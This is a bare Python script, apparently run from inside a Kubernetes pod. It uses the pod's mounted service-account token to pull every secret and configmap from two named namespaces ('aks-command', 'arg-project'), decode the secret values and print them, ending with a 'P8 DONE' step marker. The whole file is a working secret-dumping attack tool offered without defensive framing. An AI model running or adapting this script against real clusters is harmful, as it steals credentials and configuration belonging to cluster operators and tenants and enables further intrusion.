import ssl, http.client, json, base64
tok=open('/var/run/secrets/kubernetes.io/serviceaccount/token').read().strip()
ctx=ssl.create_default_context(cafile='/var/run/secrets/kubernetes.io/serviceaccount/ca.crt')
def get(path):
    c=http.client.HTTPSConnection('kubernetes.default.svc',443,context=ctx,timeout=30)
    c.request('GET',path,headers={'Authorization':'Bearer '+tok})
    r=c.getresponse(); b=r.read().decode('utf-8','replace'); c.close()
    return r.status,b
def show(n, kind):
    st,b=get('/api/v1/namespaces/'+n+'/'+kind)
    print('@@ %s %s status=%d' % (kind, n, st))
    if st!=200:
        print('   ERR', b[:400]); return
    for it in json.loads(b).get('items',[]):
        nm=it['metadata']['name']; data=it.get('data',{}) or {}
        print('@@@ %s %s %s type=%s keys=%d' % (kind, n, nm, it.get('type',''), len(data)))
        for k,v in data.items():
            if kind=='secrets':
                try: vd=base64.b64decode(v).decode('utf-8','replace')
                except: vd='<b64>'+str(v)[:200]
            else: vd=v
            print('    %s = %s' % (k, vd[:1500]))
for n in ['aks-command','arg-project']:
    show(n,'secrets'); show(n,'configmaps')
print('@@@ P8 DONE')
